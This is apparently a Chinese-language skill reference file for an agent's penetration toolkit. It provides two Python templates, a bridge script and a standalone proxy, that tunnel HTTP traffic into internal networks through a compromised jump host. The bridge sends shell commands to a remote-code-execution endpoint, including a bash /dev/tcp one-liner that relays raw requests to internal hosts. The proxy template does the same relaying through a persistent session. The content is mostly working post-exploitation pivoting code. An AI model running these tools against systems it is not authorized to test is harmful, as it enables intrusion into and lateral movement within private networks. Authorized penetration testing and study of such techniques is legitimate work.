# 可定制代理脚本模板 (`custom-templates`)

当内置参数（`--mode rce-http` / `--mode ssrf` / `--mode socks5`）不足以表达目标的定制协议（如需要登录 Cookie、HMAC 签名、多字段加密参数、非标 JSON/HTML 包装或数据库/RPC 通道）时，按下面两种方式二选一快速改写到 `./artifacts/`：

- **模板 A（推荐，`~40` 行）**：复用 `pivot_proxy.py` 处理 HTTP/1.1 协议解析、`CONNECT --tls-mitm`、限速与并发，你只写一个 `forward_request(req)` 桥接脚本 `./artifacts/bridge.py`。
- **模板 B（`~95` 行）**：完全独立运行的单文件本地代理 `./artifacts/standalone_proxy.py`，适合需要跨请求复用持久化 `requests.Session`、连接池或深度改写请求头/响应体的场景。

---

## 模板 A：插件式桥接脚本 `./artifacts/bridge.py`（配合 `--mode cmd`）

只修改 `forward_request(req)` 函数即可，其余 HTTP 解析、HTTPS MITM 隧道和限速全部交给 `pivot_proxy.py`：

```python
#!/usr/bin/env python3
"""Custom bridge for `pivot_proxy.py --mode cmd --bridge-cmd 'python3 ./artifacts/bridge.py'`."""

import base64
import json
import re
import sys
import urllib.request

JUMP_URL = "http://JUMP_HOST:PORT/api/exec"  # TODO: 替换为真实跳板接口
TIMEOUT = 10


def exec_on_jump(shell_cmd: str) -> bytes:
    """TODO: 按目标协议改写鉴权头、Cookie、签名或参数封装。"""
    payload = json.dumps({"cmd": shell_cmd}).encode("utf-8")
    req = urllib.request.Request(
        JUMP_URL,
        data=payload,
        headers={
            "Content-Type": "application/json",
            # "Authorization": "Bearer <TOKEN>",
        },
        method="POST",
    )
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    with opener.open(req, timeout=TIMEOUT) as resp:
        data = json.loads(resp.read().decode("utf-8", "replace"))
    # TODO: 按目标返回结构提取输出字段
    return data["output"].encode("utf-8", "replace")


def forward_request(req: dict) -> dict:
    """req 字段: method, url, host, port, tls, path, headers, body_b64, raw_request_b64."""
    host = req["host"]
    port = int(req["port"])
    raw_b64 = req["raw_request_b64"]

    # 方式 1：通过跳板 bash /dev/tcp 透传原始 HTTP 请求（无需 curl/python）
    shell_cmd = (
        f"bash -c 'exec 3<>/dev/tcp/{host}/{port} && "
        f"printf \"%s\" \"{raw_b64}\" | base64 -d >&3 && "
        f"cat <&3 | base64'"
    )
    out = exec_on_jump(shell_cmd)
    cleaned = re.sub(rb"[^A-Za-z0-9+/=]", b"", out)
    return {"raw_response_b64": cleaned.decode("ascii")}

    # 方式 2（若通道直接返回 HTTP 状态码+正文而非原始字节，可改为返回结构化 JSON）：
    # return {
    #     "status": 200,
    #     "reason": "OK",
    #     "headers": {"Content-Type": "application/json"},
    #     "body_b64": base64.b64encode(out).decode("ascii"),
    # }


if __name__ == "__main__":
    req_data = json.load(sys.stdin)
    sys.stdout.write(json.dumps(forward_request(req_data)))
```

启动命令（用 `background_process` 拉起长驻）：

```bash
SKILL_DIR="$(find /opt/suisei-skills ./skills -maxdepth 2 -name pivot-http-proxy -type d 2>/dev/null | head -n 1)"
chmod +x ./artifacts/bridge.py
python3 "$SKILL_DIR/scripts/pivot_proxy.py" \
  --mode cmd \
  --bridge-cmd 'python3 ./artifacts/bridge.py' \
  --rps 3 \
  --tls-mitm \
  --listen 127.0.0.1:18080
```

---

## 模板 B：单文件独立 HTTP 代理 `./artifacts/standalone_proxy.py`

需要跨请求复用 `requests.Session`（例如每次必须先带登录 Cookie/CSRF Token 再请求跳板）或定制路由重写时，直接复制本文件到 `./artifacts/standalone_proxy.py` 并修改 `forward(...)`：

```python
#!/usr/bin/env python3
"""Standalone customizable HTTP proxy template (zero framework coupling)."""

import base64
import re
import sys
import urllib.parse
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

import requests

# TODO: 维护跳板侧持久化会话（不走环境代理）
SESSION = requests.Session()
SESSION.trust_env = False
JUMP_ENDPOINT = "http://JUMP_HOST:PORT/api/relay"  # TODO: 修改为跳板入口
LISTEN = ("127.0.0.1", 18080)


def forward(method: str, url: str, host: str, port: int, path: str, headers: dict, body: bytes):
    """TODO: 将收到的内网 HTTP 请求转发给跳板，返回 (status, resp_headers_dict, resp_body_bytes)。"""
    # 示例：把原始请求拼成文本/Base64 通过持久 Session 发给跳板
    req_lines = [f"{method} {path} HTTP/1.1", f"Host: {host}:{port}", "Connection: close"]
    for k, v in headers.items():
        if k.lower() not in ("host", "connection", "proxy-connection", "transfer-encoding"):
            req_lines.append(f"{k}: {v}")
    if body and "content-length" not in {k.lower() for k in headers}:
        req_lines.append(f"Content-Length: {len(body)}")
    raw_req = ("\r\n".join(req_lines) + "\r\n\r\n").encode("latin-1") + body
    b64_req = base64.b64encode(raw_req).decode("ascii")

    # TODO: 替换为目标真实的传参与响应解析逻辑
    r = SESSION.post(JUMP_ENDPOINT, json={"target": f"{host}:{port}", "raw_b64": b64_req}, timeout=12)
    raw_resp = base64.b64decode(re.sub(r"[^A-Za-z0-9+/=]", "", r.json()["data"]))
    head, _, resp_body = raw_resp.partition(b"\r\n\r\n")
    lines = head.decode("latin-1", "replace").splitlines()
    m = re.match(r"HTTP/\d(?:\.\d)?\s+(\d{3})", lines[0]) if lines else None
    status = int(m.group(1)) if m else 200
    resp_headers = {}
    for line in lines[1:]:
        if ":" in line:
            k, v = line.split(":", 1)
            if k.strip().lower() not in ("transfer-encoding", "connection", "content-length"):
                resp_headers[k.strip()] = v.strip()
    return status, resp_headers, resp_body


class CustomProxyHandler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, fmt, *args):
        pass

    def _handle(self):
        parsed = urllib.parse.urlsplit(self.path)
        host_hdr = self.headers.get("Host", "")
        netloc = parsed.netloc or host_hdr
        host, _, p = netloc.partition(":")
        port = int(p) if p.isdigit() else 80
        path = (parsed.path or "/") + (f"?{parsed.query}" if parsed.query else "")
        url = self.path if parsed.scheme else f"http://{netloc}{path}"
        cl = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(cl) if cl > 0 else b""
        try:
            status, resp_hdrs, resp_body = forward(
                self.command, url, host, port, path, dict(self.headers.items()), body
            )
        except Exception as exc:
            err = f"proxy forward error: {exc}\n".encode("utf-8")
            self.send_response(502)
            self.send_header("Content-Length", str(len(err)))
            self.send_header("Connection", "close")
            self.end_headers()
            self.wfile.write(err)
            return

        self.send_response(status)
        for k, v in resp_hdrs.items():
            self.send_header(k, v)
        self.send_header("Content-Length", str(len(resp_body)))
        self.send_header("Connection", "close")
        self.end_headers()
        if self.command != "HEAD" and resp_body:
            self.wfile.write(resp_body)

    do_GET = do_POST = do_PUT = do_DELETE = do_PATCH = do_HEAD = do_OPTIONS = _handle


if __name__ == "__main__":
    listen_port = int(sys.argv[1]) if len(sys.argv) > 1 else LISTEN[1]
    srv = ThreadingHTTPServer((LISTEN[0], listen_port), CustomProxyHandler)
    print(f"[custom-proxy] listening on http://{LISTEN[0]}:{srv.server_address[1]}", flush=True)
    srv.serve_forever()
```
